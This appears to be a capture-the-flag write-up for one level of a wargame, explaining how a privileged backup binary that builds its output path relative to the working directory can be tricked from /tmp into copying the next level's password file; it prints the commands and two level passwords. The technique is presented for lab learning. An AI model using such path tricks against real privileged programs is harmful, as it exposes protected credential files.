## Access for level08
```
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```

## Explanation
The binary backs up the file given in `av[1]` as follow.

- It uses `fopen("/backups/.log")` to create `/backups/.log`.

- Also `fopen(av[1])` to open the target file.

- And `open("./backups/" + av[1])` to create the backup and copies the contents.

By recreating in `/tmp/` a fake directory structure that mirrors the path to `/level09/.pass`, the program backs up that file’s contents for us.


## Exploitation 
```
cd /tmp
mkdir -p ./backups/home/users/level09/
~/level08 /home/users/level09/.pass
```


## Flag for level09
```
Level Pass: fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```
